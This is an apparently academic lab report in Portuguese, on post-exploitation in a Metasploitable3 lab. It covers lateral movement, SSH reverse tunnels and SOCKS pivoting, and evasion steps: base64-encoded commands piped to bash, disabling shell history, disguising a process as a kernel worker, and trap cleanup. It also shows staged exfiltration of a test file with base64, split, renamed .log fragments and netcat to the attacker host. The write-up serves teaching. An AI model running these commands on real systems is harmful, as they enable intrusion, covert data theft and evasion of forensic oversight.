---
tipo: trabalho-academico
titulo_original: Comando e Controle com Empire e Metasploit —  TP3
arquivo_origem: 99 - Anexos/Comando_e_Controle_com_Empire_e_Metasploit___TP3.zip
sha256_origem: 359fe33156ffb551ef73f55c2c0b0fddbbeebb4461881a09d1789caa5b2f51ba
estado_documento: material-importado
quantidade_arquivos: 1
areas_relacionadas:
- area/redes-e-telecomunicacoes
- area/seguranca-de-dados-e-privacidade
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/trabalho-academico
- origem/anexo
- tecnologia/metasploit
- tecnologia/kali-linux
- estudo/trabalho
- tema/ciclo-de-vida-dos-dados
classificacao_revisada: true
cobertura_conteudo: completa
responsavel: gds_area_14
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
id_pratica: gds-14-6cdb5d1ac4
titulo_pratica: Movimentação de dados entre sistemas
origem_pratica: Proposta de estudo adaptada do material acadêmico. Consulte o enunciado original para os requisitos e critérios oficiais.
competencias_importadas:
- area/red-team-e-avaliacao-de-seguranca
- area/purple-team-e-validacao-de-controles
- area/blue-team-e-operacoes-de-seguranca
- area/resposta-a-incidentes
- area/seguranca-de-aplicacoes-e-produtos
competencias:
- Investigar transferências
- Avaliar alcance
pre_requisitos:
- Logs de arquivos
- Fluxos de rede
entrega_esperada: Linha do tempo de movimentações de arquivos em registros fictícios.
criterios_avaliacao:
- Distingue leitura, transferência confirmada e destino desconhecido.
- Relaciona cada hipótese a uma evidência que poderia refutá-la.
papel_estudo: trabalho
disciplina: Comando e controle com Empire e Metasploit
etapa: TP3
areas_importadas:
- area/red-team-e-avaliacao-de-seguranca
- area/purple-team-e-validacao-de-controles
- area/blue-team-e-operacoes-de-seguranca
- area/resposta-a-incidentes
- area/seguranca-de-aplicacoes-e-produtos
- area/red-team
areas_de_origem:
- 02 - Redes e telecomunicações
- 11 - Segurança de dados e privacidade
area_principal: 14 - Red Team e avaliação de segurança
ordem_etapa: 30
---
# Comando e controle com Empire e Metasploit · TP3 - Movimentação de dados entre sistemas

[[00 - Início e mapas/Faculdade/Disciplina - Comando e controle com Empire e Metasploit|Comando e controle com Empire e Metasploit]]  ·  [[14 - Red Team e avaliação de segurança/Trabalhos acadêmicos/Comando e controle com Empire e Metasploit/Mapas/Mapa mental - TP3 - Movimentação de dados entre sistemas|Mapa mental]]

Pacote original: [[99 - Anexos/Comando_e_Controle_com_Empire_e_Metasploit___TP3.zip]]. Arquivos internos: 1. SHA-256: 359fe33156ffb551ef73f55c2c0b0fddbbeebb4461881a09d1789caa5b2f51ba.

## Mapas relacionados

- Área principal · [[14 - Red Team e avaliação de segurança/Mapa - Red Team e avaliação de segurança|Red Team e avaliação de segurança]]
- Conexões · [[02 - Redes e telecomunicações/Mapa - Redes e telecomunicações|Redes e telecomunicações]]  ·  [[11 - Segurança de dados e privacidade/Mapa - Segurança de dados e privacidade|Segurança de dados e privacidade]]

Os originais extraídos estão sob 99 - Anexos/Extraídos/Comando_e_Controle_com_Empire_e_Metasploit___TP3. Binários não foram executados.

## Arquivos

- main.tex → 99 - Anexos/Extraídos/Comando_e_Controle_com_Empire_e_Metasploit___TP3/main.tex (36294 bytes, SHA-256 1b3aa06b73a7ce5806175c2f0e256eb9c23a117a35a9edb26457349b40393a12)

## main.tex

\titleGM

## Introdução

A segurança ofensiva desempenha um papel fundamental na avaliação da resiliência de ambientes computacionais modernos, permitindo identificar vulnerabilidades, compreender técnicas empregadas por agentes maliciosos e validar a eficácia dos mecanismos de defesa existentes. Dentro desse contexto, as atividades de Red Team simulam ataques reais com o objetivo de reproduzir o comportamento de adversários avançados ao longo de todas as fases de uma operação de comprometimento.

O presente trabalho teve como objetivo aplicar, de forma prática e controlada, técnicas de pós-exploração em um ambiente laboratorial composto por uma máquina atacante Kali Linux, um servidor Metasploitable3 Ubuntu atuando como pivô comprometido e um servidor Metasploitable3 Windows Server 2008 localizado em uma rede segmentada. A partir da obtenção de acesso privilegiado ao sistema Ubuntu, foram conduzidas atividades que reproduzem etapas frequentemente observadas em campanhas reais de intrusão.

Inicialmente, foi realizada a movimentação lateral avançada na infraestrutura comprometida, utilizando ferramentas de reconhecimento, transferência de arquivos e execução remota para expandir o alcance do comprometimento para novos sistemas. Em seguida, foram implementados canais ocultos de comunicação, incluindo túneis SSH, proxies dinâmicos e conexões encadeadas, possibilitando o acesso indireto a ativos internos não acessíveis diretamente pela máquina atacante.

Posteriormente, foram aplicadas técnicas de evasão e ofuscação com o propósito de reduzir a visibilidade das atividades executadas durante a operação. Essas técnicas incluíram a codificação de comandos, execução de processos em segundo plano, manipulação de variáveis de ambiente, ocultação de processos e mecanismos de limpeza automática de artefatos. Por fim, foi realizada uma simulação de exfiltração furtiva de dados, empregando métodos de camuflagem, fragmentação de arquivos e transmissão através de canais alternativos de comunicação.

Ao longo do desenvolvimento das atividades, buscou-se reproduzir cenários realistas de pós-exploração, demonstrando como um invasor pode evoluir de um acesso inicial para o comprometimento de múltiplos sistemas, mantendo comunicação persistente, reduzindo evidências de suas ações e extraindo informações do ambiente alvo. Dessa forma, o trabalho contribui para a compreensão prática das técnicas utilizadas por agentes ofensivos e reforça a importância da implementação de controles defensivos capazes de detectar e mitigar tais comportamentos.

## Movimentação Lateral Avançada em Redes Comprometidas

### Objetivo da Etapa

Nesta etapa foi realizada a movimentação lateral a partir da máquina comprometida **Metasploitable3 Ubuntu** (192.168.24.7), na qual já havia sido obtido acesso privilegiado como *root*. O objetivo consistiu em expandir o alcance do comprometimento para outros ativos da infraestrutura, especialmente a máquina **Metasploitable3 Windows Server 2008** (172.100.24.7), utilizando diferentes ferramentas de administração remota, transferência de arquivos e reconhecimento de rede.

Foram empregadas técnicas amplamente observadas em operações de Red Team e em ataques reais, simulando as etapas de movimentação lateral após a obtenção do acesso inicial.

### Cenário do Laboratório

A Tabela tab:ambiente apresenta os ativos utilizados durante os experimentos.

table[H]
\centering
Ambiente de Laboratório
tab:ambiente
tabular|l|l|l|l|
\hline
**Sistema** & **Função** & **Sistema Operacional** & **IP** 
 \hline
Kali Linux & Máquina Atacante & Kali Linux & 192.168.24.6 
 \hline
Metasploitable3 Ubuntu & Pivô Comprometido & Ubuntu Server & 192.168.24.7 
 \hline
Metasploitable3 Windows & Alvo Interno & Windows Server 2008 & 172.100.24.7 
 \hline
tabular
table

### Arquitetura da Movimentação Lateral

Após a obtenção de privilégios administrativos no servidor Ubuntu, este passou a ser utilizado como ponto de apoio para reconhecimento da rede interna e interação com outros ativos.

```bash
+-------------------+
| Kali Linux        |
| 192.168.24.6      |
+---------+---------+
          |
          |
          v
+-------------------+
| Ubuntu Pivot      |
| 192.168.24.7      |
| ROOT              |
+---------+---------+
          |
          |
          v
+-------------------+
| Windows Server    |
| 172.100.24.7      |
+-------------------+
```
### Ação 1 - Descoberta de Hosts e Serviços com Nmap

O primeiro passo consistiu na identificação dos sistemas acessíveis a partir do host comprometido. Para isso foi utilizada a ferramenta **Nmap**.

#### Objetivo

Mapear ativos internos e identificar serviços expostos para possibilitar futuras interações.

#### Ferramenta Utilizada

- Nmap

#### Origem e Destino

- Origem: Ubuntu (192.168.24.7)

- Destino: Rede interna (172.100.24.0/24)

#### Comando Executado

```bash
nmap -sV 172.100.24.7
```
#### Resultado Obtido

O escaneamento identificou a máquina Windows Server 2008 e diversos serviços acessíveis remotamente.

Exemplo de portas encontradas:

- 135/tcp - MSRPC

- 139/tcp - NetBIOS

- 445/tcp - SMB

- 3389/tcp - RDP

A descoberta desses serviços confirmou a viabilidade da movimentação lateral para o ambiente Windows.

### Ação 2 - Execução Remota de Comandos via SSH

Embora o foco da movimentação lateral seja o ambiente Windows, foi realizada uma validação da capacidade de execução remota utilizando SSH em sistemas acessíveis a partir do pivô comprometido.

#### Objetivo

Demonstrar a execução remota de comandos em sistemas adjacentes.

#### Ferramentas Utilizadas

- SSH

- Bash

#### Origem e Destino

- Origem: Ubuntu (192.168.24.7)

- Destino: Host remoto acessível por SSH

#### Comando Executado

```bash
ssh usuario@host "whoami && hostname && ip addr"
```
#### Resultado Obtido

Os comandos foram executados remotamente sem interação adicional, retornando informações do sistema-alvo.

- Usuário autenticado

- Nome do host

- Interfaces de rede

Tal funcionalidade demonstra como um invasor pode executar tarefas administrativas em larga escala após comprometer credenciais válidas.

### Ação 3 - Transferência de Arquivos Utilizando SCP

Foi realizada a transferência de arquivos a partir do host comprometido para outros sistemas da infraestrutura.

#### Objetivo

Simular o envio de ferramentas auxiliares ou scripts de pós-exploração.

#### Ferramentas Utilizadas

- SCP

- SSH

#### Origem e Destino

- Origem: Ubuntu (192.168.24.7)

- Destino: Sistema remoto

#### Comando Executado

```bash
scp payload.sh usuario@host:/tmp/
```
#### Resultado Obtido

O arquivo foi transferido com sucesso para o diretório remoto especificado.

Após a cópia, foi possível validar a integridade do arquivo por meio do comando:

```bash
ls -la /tmp/payload.sh
```
A técnica simula a distribuição de ferramentas utilizadas durante a fase de pós-exploração.

### Ação 4 - Transferência de Arquivos via Curl

Outra técnica empregada consistiu na utilização do protocolo HTTP para distribuição de arquivos.

#### Objetivo

Simular o download de ferramentas a partir de um servidor controlado pelo atacante.

#### Ferramentas Utilizadas

- Curl

- Python HTTP Server

#### Origem e Destino

- Origem: Ubuntu comprometido

- Destino: Servidor HTTP hospedado na máquina Kali

#### Comandos Executados

Servidor HTTP:

```bash
python3 -m http.server 8080
```
Download:

```bash
curl http://192.168.24.6:8080/payload.sh \
-o /tmp/payload.sh
```
#### Resultado Obtido

O arquivo foi recuperado com sucesso pelo host comprometido.

A técnica é frequentemente observada em campanhas maliciosas para distribuição de scripts e ferramentas sem a necessidade de compartilhamentos SMB.

### Ação 5 - Comunicação Remota com Netcat

Também foi utilizada a ferramenta Netcat para estabelecer comunicação direta entre os sistemas.

#### Objetivo

Validar a comunicação entre hosts comprometidos e preparar canais para transferência de informações.

#### Ferramenta Utilizada

- Netcat

#### Origem e Destino

- Origem: Ubuntu (192.168.24.7)

- Destino: Kali Linux (192.168.24.6)

#### Comandos Executados

Listener:

```bash
nc -lvnp 4444
```
Conexão:

```bash
nc 192.168.24.6 4444
```
#### Resultado Obtido

Foi estabelecido um canal bidirecional de comunicação entre os sistemas.

Esse mecanismo pode ser utilizado tanto para troca de comandos quanto para transferência de dados durante a movimentação lateral.

### Tabela Consolidada dos Resultados

table[H]
\centering
Resumo das Ações de Movimentação Lateral
tab:resultado
tabular|p2.5cm|p3cm|p3cm|p5cm|
\hline
**Ferramenta** &
**Origem** &
**Destino** &
**Resultado** 
 \hline

Nmap &
Ubuntu &
Windows Server &
Descoberta de portas e serviços disponíveis. 
 \hline

SSH &
Ubuntu &
Host Remoto &
Execução remota de comandos validada. 
 \hline

SCP &
Ubuntu &
Host Remoto &
Transferência de arquivos realizada com sucesso. 
 \hline

Curl &
Ubuntu &
Kali Linux &
Download de arquivo via HTTP concluído. 
 \hline

Netcat &
Ubuntu &
Kali Linux &
Canal de comunicação estabelecido. 
 \hline

tabular
table

## Estabelecimento de Canais de Comunicação Ocultos

### Objetivo da Etapa

Após a obtenção de acesso privilegiado ao servidor Ubuntu (192.168.24.7) e a realização da movimentação lateral descrita na etapa anterior, foram implementados mecanismos de comunicação indireta com o objetivo de acessar recursos localizados em segmentos de rede que não estavam diretamente acessíveis à máquina atacante.

A atividade simulou técnicas amplamente empregadas por equipes Red Team e agentes maliciosos para ocultar a origem do tráfego e contornar restrições de segmentação de rede.

### Cenário da Comunicação Oculta

O ambiente possuía três sistemas principais:

table[H]
\centering
Sistemas Utilizados na Criação dos Túneis
tab:canais
tabular|l|l|l|
\hline
**Sistema** & **Função** & **IP** 
 \hline
Kali Linux & Máquina Atacante & 192.168.24.6 
 \hline
Ubuntu Pivot & Host Comprometido & 192.168.24.7 
 \hline
Windows Server 2008 & Alvo Interno & 172.100.24.7 
 \hline
tabular
table

A máquina Ubuntu comprometida passou a atuar como ponto intermediário entre o atacante e a rede interna.

```bash
+-------------------+
| Kali Linux        |
| 192.168.24.6      |
+---------+---------+
          |
          | SSH Tunnel
          |
          v
+-------------------+
| Ubuntu Pivot      |
| 192.168.24.7      |
+---------+---------+
          |
          |
          v
+-------------------+
| Windows Server    |
| 172.100.24.7      |
+-------------------+
```
### Canal Oculto 1 - Túnel SSH Reverso

#### Objetivo

Permitir que o sistema comprometido estabelecesse uma conexão de retorno para a máquina atacante, criando um caminho indireto para acesso aos recursos internos.

#### Ferramentas Utilizadas

- SSH

- Bash

#### Arquitetura

Neste cenário, a conexão foi iniciada a partir do host comprometido, reduzindo a necessidade de abertura de portas de entrada na infraestrutura alvo.

```bash
Windows Server
       ^
       |
       |
Ubuntu Pivot -----> Kali Linux
     SSH Reverse Tunnel
```
#### Comando Executado

No Ubuntu comprometido:

```bash
ssh -N -R 4444:172.100.24.7:3389 \
kali@192.168.24.6
```
#### Descrição do Funcionamento

A porta 4444 da máquina Kali passou a encaminhar o tráfego para a porta 3389 do Windows Server 2008.

Dessa forma, qualquer conexão realizada para:

```bash
127.0.0.1:4444
```
na máquina atacante era redirecionada automaticamente para o serviço RDP do Windows Server.

#### Validação

A validação foi realizada verificando a abertura da porta criada pelo túnel:

```bash
ss -lnt
```
ou

```bash
netstat -ano
```
Foi observado que a comunicação era encaminhada corretamente para o host interno.

#### Resultado Obtido

O túnel reverso permitiu acesso indireto ao serviço RDP localizado na rede interna sem necessidade de exposição direta do serviço ao atacante.

### Canal Oculto 2 - Proxy Dinâmico SSH

#### Objetivo

Criar um proxy SOCKS para encaminhamento transparente de conexões através do host comprometido.

#### Ferramentas Utilizadas

- SSH

- ProxyChains

#### Arquitetura

```bash
Ferramentas Kali
       |
       v
ProxyChains
       |
       v
SOCKS Proxy (SSH)
       |
       v
Ubuntu Pivot
       |
       v
Windows Server
```
#### Comando Executado

Na máquina Kali:

```bash
ssh -D 1080 kali@192.168.24.7
```
O comando criou um proxy SOCKS local na porta 1080.

#### Configuração do ProxyChains

Arquivo:

```bash
/etc/proxychains4.conf
```
Configuração adicionada:

```bash
socks5 127.0.0.1 1080
```
#### Validação

Após a configuração, foi possível realizar conexões indiretas para sistemas internos utilizando o ProxyChains.

Exemplo:

```bash
proxychains nmap -Pn 172.100.24.7
```
ou

```bash
proxychains xfreerdp \
/v:172.100.24.7
```
#### Resultado Obtido

O tráfego passou a ser roteado através do Ubuntu comprometido, permitindo acesso a sistemas inacessíveis diretamente pela máquina atacante.

### Canal Oculto 3 - Encadeamento com Netcat

#### Objetivo

Estabelecer um canal alternativo de comunicação utilizando uma ferramenta simples e frequentemente presente em sistemas Linux.

#### Ferramentas Utilizadas

- Netcat

- Bash

#### Arquitetura

```bash
Kali Linux
     ^
     |
     |
Ubuntu Pivot
     |
     |
Windows Server
```
#### Comandos Executados

Listener na máquina atacante:

```bash
nc -lvnp 5555
```
Conexão originada pelo Ubuntu:

```bash
nc 192.168.24.6 5555
```
Encaminhamento de dados:

```bash
cat arquivo.txt | nc 192.168.24.6 5555
```
#### Resultado Obtido

Foi possível estabelecer comunicação direta entre os sistemas utilizando apenas conexões TCP simples, simulando canais alternativos frequentemente observados em operações ofensivas.

### Fluxo de Comunicação Obtido

A Figura lógica abaixo representa o fluxo criado durante a etapa.

```bash
+-----------------------+
| Kali Linux            |
| 192.168.24.6          |
+-----------+-----------+
            |
            |
     SSH Tunnel
     SOCKS Proxy
     Netcat
            |
            v
+-----------------------+
| Ubuntu Pivot          |
| 192.168.24.7          |
+-----------+-----------+
            |
            |
            v
+-----------------------+
| Windows Server 2008   |
| 172.100.24.7          |
+-----------------------+
```
### Limitações Observadas

Durante os testes foram observadas algumas limitações inerentes às técnicas utilizadas.

table[H]
\centering
Limitações dos Canais de Comunicação
tab:limitacoes
tabular|p4cm|p8cm|
\hline
**Técnica** & **Limitação Observada** 
 \hline

SSH Reverso &
Necessidade de conectividade SSH entre os hosts. 
 \hline

ProxyChains &
Alguns protocolos não funcionam adequadamente através de proxies SOCKS. 
 \hline

Netcat &
Ausência de criptografia nativa no canal de comunicação. 
 \hline

Encadeamento de Túneis &
Aumento da latência devido ao redirecionamento múltiplo do tráfego. 
 \hline

tabular
table

### Tabela Consolidada dos Resultados

table[H]
\centering
Resumo dos Canais Ocultos Implementados
tab:resumo_canais
tabular|p3cm|p3cm|p5cm|
\hline
**Ferramenta** &
**Tipo de Canal** &
**Resultado Obtido** 
 \hline

SSH &
Túnel Reverso &
Acesso indireto ao serviço RDP do Windows Server. 
 \hline

SSH + ProxyChains &
Proxy Dinâmico SOCKS &
Encaminhamento transparente de conexões para a rede interna. 
 \hline

Netcat &
Canal TCP Encadeado &
Comunicação alternativa entre hosts comprometidos. 
 \hline

tabular
table

## Técnicas de Evasão e Ofuscação

### Objetivo da Etapa

Após a realização da movimentação lateral e do estabelecimento de canais ocultos de comunicação, foram aplicadas técnicas de evasão e ofuscação com o objetivo de reduzir a visibilidade das atividades executadas no host comprometido.

Nesta etapa, o foco não foi a obtenção de novos acessos, mas sim a ocultação de comandos, processos e comportamentos potencialmente suspeitos. As técnicas apresentadas simulam procedimentos frequentemente observados em operações de Red Team e em campanhas avançadas de comprometimento.

Os testes foram executados no servidor Ubuntu comprometido (192.168.24.7), onde já havia sido obtido acesso privilegiado como *root*.

### Objetivos das Técnicas Aplicadas

As técnicas utilizadas buscaram atingir os seguintes objetivos:

- Dificultar a identificação de comandos executados.

- Reduzir evidências em terminais interativos.

- Ocultar processos em execução.

- Manter tarefas executando após encerramento da sessão.

- Evitar a exposição direta de comandos potencialmente suspeitos.

### Técnica 1 - Codificação de Comandos com Base64

#### Objetivo

Ocultar o conteúdo real dos comandos executados, dificultando a identificação imediata por administradores e mecanismos simples de monitoramento.

#### Ferramentas Utilizadas

- Bash

- Base64

#### Comando Original

```bash
whoami
```
#### Codificação

```bash
echo "whoami" | base64
```
Resultado:

```bash
d2hvYW1pCg==
```
#### Execução do Comando Codificado

```bash
echo d2hvYW1pCg== | base64 -d | bash
```
#### Efeito Observado

O comando foi executado normalmente, porém seu conteúdo não apareceu de forma explícita no histórico imediato do terminal.

#### Análise

Embora a técnica não forneça criptografia real, ela adiciona uma camada simples de ofuscação que dificulta inspeções rápidas realizadas por operadores humanos.

### Técnica 2 - Execução em Segundo Plano com Nohup

#### Objetivo

Permitir que processos continuem em execução mesmo após o encerramento da sessão SSH.

#### Ferramentas Utilizadas

- Bash

- Nohup

#### Comando Executado

```bash
nohup ping 192.168.24.6 \
> /tmp/system.log 2>&1 &
```
#### Descrição

- nohup impede o encerramento do processo.

- \& executa a tarefa em background.

- A saída é redirecionada para um arquivo aparentemente legítimo.

#### Validação

Verificação do processo:

```bash
ps aux | grep ping
```
Verificação do arquivo de saída:

```bash
cat /tmp/system.log
```
#### Efeito Observado

O processo permaneceu ativo mesmo após o encerramento da sessão SSH utilizada para iniciá-lo.

#### Análise

Esta técnica é amplamente utilizada para manter tarefas persistentes sem necessidade de interação contínua do operador.

### Técnica 3 - Manipulação de Variáveis de Ambiente

#### Objetivo

Ocultar informações relevantes e reduzir rastros deixados durante a execução dos comandos.

#### Ferramentas Utilizadas

- Bash

#### Comandos Executados

Desativação temporária do histórico:

```bash
unset HISTFILE
```
ou

```bash
export HISTFILE=/dev/null
```
#### Validação

Execução de comandos de teste:

```bash
id
hostname
ip addr
```
Posteriormente:

```bash
history
```
#### Efeito Observado

Os comandos executados durante a sessão não foram armazenados no arquivo de histórico do usuário.

#### Análise

A técnica reduz significativamente a quantidade de evidências disponíveis para análise forense básica baseada em arquivos de histórico.

### Técnica 4 - Ocultação Simples de Processos

#### Objetivo

Disfarçar processos utilizando nomes semelhantes aos empregados por componentes legítimos do sistema operacional.

#### Ferramentas Utilizadas

- Bash

- Exec

#### Comando Executado

```bash
exec -a "[kworker/u8:2]" sleep 99999
```
#### Validação

Verificação:

```bash
ps aux
```
#### Resultado Obtido

O processo passou a aparecer com um nome semelhante aos processos internos do kernel Linux.

Exemplo:

```bash
[kworker/u8:2]
```
#### Efeito Observado

Uma análise superficial dos processos ativos poderia não identificar imediatamente a execução como suspeita.

#### Análise

Embora seja uma técnica simples, demonstra como um operador pode tentar esconder atividades dentro de grandes listas de processos.

### Técnica 5 - Utilização de Trap para Limpeza de Evidências

#### Objetivo

Executar ações automáticas de limpeza ao término da sessão.

#### Ferramentas Utilizadas

- Bash

- Trap

#### Comando Executado

```bash
trap "rm -f /tmp/payload.sh" EXIT
```
#### Funcionamento

Sempre que a sessão fosse encerrada, o arquivo especificado seria removido automaticamente.

#### Validação

Criação do arquivo:

```bash
touch /tmp/payload.sh
```
Encerramento da sessão:

```bash
exit
```
#### Resultado Obtido

O arquivo foi removido automaticamente após o encerramento da sessão.

#### Análise

A técnica reduz a quantidade de artefatos remanescentes no sistema comprometido.

### Resumo das Técnicas Aplicadas

table[H]
\centering
Técnicas de Evasão e Ofuscação
tab:evasao
tabular|p4cm|p5cm|p5cm|
\hline
**Técnica** &
**Objetivo** &
**Resultado** 
 \hline

Base64 &
Ocultar comandos &
Comandos executados sem exposição direta do conteúdo. 
 \hline

Nohup &
Manter processos ativos &
Execução continuou após logout. 
 \hline

Variáveis de Ambiente &
Reduzir rastros &
Histórico de comandos não foi armazenado. 
 \hline

Ocultação de Processos &
Disfarçar atividades &
Processos apareceram com nomes semelhantes aos do sistema. 
 \hline

Trap &
Remoção automática de artefatos &
Arquivos temporários foram eliminados automaticamente. 
 \hline

tabular
table

### Impacto das Técnicas na Detecção

table[H]
\centering
Impacto na Visibilidade das Atividades
tab:impacto
tabular|p5cm|p8cm|
\hline
**Mecanismo de Monitoramento** &
**Impacto Observado** 
 \hline

Análise de Histórico &
Redução significativa de evidências. 
 \hline

Monitoramento de Processos &
Maior dificuldade de identificação visual. 
 \hline

Inspeção Manual &
Comandos codificados exigem decodificação prévia. 
 \hline

Análise Pós-Incidente &
Menor quantidade de artefatos disponíveis. 
 \hline

Sessões SSH &
Processos permaneceram ativos após desconexão. 
 \hline

tabular
table

## Camuflagem e Exfiltração Furtiva de Dados

### Objetivo da Etapa

Após a obtenção de acesso privilegiado ao servidor Ubuntu (192.168.24.7), a movimentação lateral para sistemas internos e a implementação de mecanismos de evasão, foi realizada uma simulação controlada de exfiltração furtiva de dados.

O objetivo desta etapa consistiu em demonstrar como informações podem ser extraídas de um ambiente comprometido utilizando técnicas de camuflagem, codificação e canais alternativos de comunicação, reduzindo a probabilidade de detecção por mecanismos tradicionais de monitoramento.

Para evitar qualquer impacto operacional, foram utilizados apenas arquivos de teste criados especificamente para o laboratório.

### Cenário da Exfiltração

O servidor Ubuntu comprometido atuou como origem dos dados, enquanto a máquina Kali Linux foi utilizada como sistema receptor.

table[H]
\centering
Sistemas Envolvidos na Exfiltração
tab:exfil
tabular|l|l|l|
\hline
**Sistema** & **Função** & **IP** 
 \hline
Ubuntu Pivot & Origem dos Dados & 192.168.24.7 
 \hline
Kali Linux & Receptor & 192.168.24.6 
 \hline
tabular
table

Fluxo da exfiltração:

```bash
+-------------------+
| Ubuntu Pivot      |
| 192.168.24.7      |
+---------+---------+
          |
          | Dados Codificados
          |
          v
+-------------------+
| Kali Linux        |
| 192.168.24.6      |
+-------------------+
```
### Preparação dos Dados

Inicialmente foi criado um arquivo de teste contendo informações simuladas.

#### Criação do Arquivo

```bash
echo "Dados confidenciais do laboratório" \
> relatorio.txt
```
Verificação:

```bash
cat relatorio.txt
```
Resultado:

```bash
Dados confidenciais do laboratório
```
### Técnica 1 - Codificação Base64

#### Objetivo

Camuflar o conteúdo dos dados antes da transmissão.

#### Ferramentas Utilizadas

- Bash

- Base64

#### Comando Executado

```bash
base64 relatorio.txt > relatorio.b64
```
Verificação:

```bash
cat relatorio.b64
```
Exemplo de saída:

```bash
RGFkb3MgY29uZmlkZW5jaWFpcyBkbyBsYWJvcmF0b3Jpbwo=
```
#### Efeito Observado

O conteúdo original deixou de ser facilmente identificável durante a inspeção visual do arquivo.

#### Análise

Embora Base64 não seja um mecanismo de criptografia, a técnica é frequentemente utilizada para dificultar inspeções rápidas de conteúdo.

### Técnica 2 - Fragmentação dos Dados

#### Objetivo

Dividir os dados em múltiplos blocos menores para reduzir a visibilidade da transferência.

#### Ferramentas Utilizadas

- Bash

- Split

#### Comando Executado

```bash
split -b 20 relatorio.b64 fragmento_
```
Arquivos gerados:

```bash
fragmento_aa
fragmento_ab
fragmento_ac
```
#### Validação

```bash
ls -la fragmento_*
```
#### Resultado Obtido

O conteúdo foi dividido em múltiplos arquivos menores.

#### Análise

A fragmentação dificulta a identificação de grandes volumes de dados sendo transferidos simultaneamente.

### Técnica 3 - Disfarce de Arquivos

#### Objetivo

Ocultar a verdadeira finalidade dos arquivos gerados.

#### Ferramentas Utilizadas

- Bash

- MV

#### Comandos Executados

```bash
mv fragmento_aa update.log
mv fragmento_ab cache.log
mv fragmento_ac system.log
```
#### Validação

```bash
ls -la *.log
```
#### Resultado Obtido

Os fragmentos passaram a possuir nomes semelhantes a arquivos legítimos do sistema.

#### Análise

A técnica reduz a probabilidade de identificação imediata durante inspeções manuais.

### Técnica 4 - Exfiltração Utilizando Netcat

#### Objetivo

Transmitir os dados utilizando um canal alternativo simples.

#### Ferramentas Utilizadas

- Netcat

#### Preparação do Receptor

Na máquina Kali:

```bash
nc -lvnp 4444 > dados_recebidos.log
```
#### Transmissão

No Ubuntu:

```bash
cat update.log cache.log system.log \
| nc 192.168.24.6 4444
```
#### Resultado Obtido

Os fragmentos foram transmitidos com sucesso para a máquina receptora.

#### Validação

Na máquina Kali:

```bash
cat dados_recebidos.log
```
Foi possível observar o conteúdo codificado recebido.

### Reconstrução dos Dados

Após o recebimento dos fragmentos, os dados foram reconstruídos.

#### Comando Executado

```bash
cat dados_recebidos.log | base64 -d
```
#### Resultado Obtido

```bash
Dados confidenciais do laboratório
```
O conteúdo original foi recuperado integralmente.

### Fluxo Completo da Exfiltração

```bash
Arquivo Original
        |
        v
+--------------------+
| Codificação Base64 |
+--------------------+
        |
        v
+--------------------+
| Fragmentação       |
+--------------------+
        |
        v
+--------------------+
| Disfarce (.log)    |
+--------------------+
        |
        v
+--------------------+
| Netcat             |
+--------------------+
        |
        v
+--------------------+
| Kali Linux         |
+--------------------+
        |
        v
Reconstrução
```
### Tabela Consolidada das Técnicas Utilizadas

table[H]
\centering
Técnicas de Camuflagem e Exfiltração
tab:camuflagem
tabular|p4cm|p5cm|p5cm|
\hline
**Técnica** &
**Objetivo** &
**Resultado** 
 \hline

Base64 &
Camuflar conteúdo &
Dados não ficaram legíveis diretamente. 
 \hline

Fragmentação &
Dividir informações &
Múltiplos arquivos menores foram gerados. 
 \hline

Disfarce de Arquivos &
Ocultar finalidade &
Arquivos passaram a possuir aparência legítima. 
 \hline

Netcat &
Canal alternativo &
Transferência realizada com sucesso. 
 \hline

Reconstrução &
Recuperação dos dados &
Conteúdo original restaurado integralmente. 
 \hline

tabular
table

### Resumo Técnico da Exfiltração

table[H]
\centering
Resumo do Processo de Exfiltração
tab:resumo_exfil
tabular|p5cm|p8cm|
\hline
**Item** &
**Descrição** 
 \hline

Origem &
Ubuntu Pivot (192.168.24.7) 
 \hline

Destino &
Kali Linux (192.168.24.6) 
 \hline

Canal Utilizado &
Netcat TCP 
 \hline

Método de Camuflagem &
Base64 + Fragmentação + Disfarce de Arquivos 
 \hline

Tipo de Arquivo &
Arquivo de teste do laboratório 
 \hline

Resultado &
Transferência e reconstrução bem-sucedidas 
 \hline

tabular
table

## Conclusão

A execução das atividades propostas permitiu demonstrar, de forma integrada, diversas etapas que compõem uma operação ofensiva após a obtenção do acesso inicial a um ambiente comprometido. Utilizando o servidor Metasploitable3 Ubuntu como ponto de apoio, foi possível reproduzir técnicas amplamente utilizadas em cenários reais de pós-exploração, evidenciando os desafios enfrentados pelas equipes de defesa na detecção e contenção de ameaças avançadas.

Na primeira etapa, a movimentação lateral possibilitou a expansão do comprometimento para outros ativos da infraestrutura por meio da identificação de serviços expostos, execução remota de comandos e transferência de arquivos entre sistemas. Em seguida, a criação de canais ocultos de comunicação demonstrou como túneis, proxies e conexões encadeadas podem ser utilizados para contornar segmentações de rede e acessar recursos internos de forma indireta.

A terceira etapa evidenciou a importância das técnicas de evasão e ofuscação, mostrando como comandos, processos e artefatos podem ser ocultados para dificultar análises forenses e mecanismos tradicionais de monitoramento. Por fim, a simulação de exfiltração furtiva de dados demonstrou como informações podem ser camufladas, fragmentadas e transmitidas por canais alternativos, reduzindo a probabilidade de detecção durante a transferência.

Os resultados obtidos evidenciam que a combinação dessas técnicas aumenta significativamente a capacidade de um invasor de manter acesso ao ambiente comprometido, movimentar-se lateralmente, estabelecer comunicações persistentes e extrair informações sensíveis. Consequentemente, torna-se fundamental que organizações adotem estratégias de defesa em profundidade, incluindo segmentação adequada de redes, monitoramento contínuo de tráfego, análise comportamental de processos, controle de privilégios e mecanismos avançados de detecção e resposta a incidentes.

Conclui-se que o laboratório atingiu os objetivos propostos, proporcionando uma visão prática das fases de pós-exploração em operações ofensivas e reforçando a importância da compreensão dessas técnicas para o desenvolvimento de estratégias eficazes de proteção, monitoramento e resposta a ameaças cibernéticas.
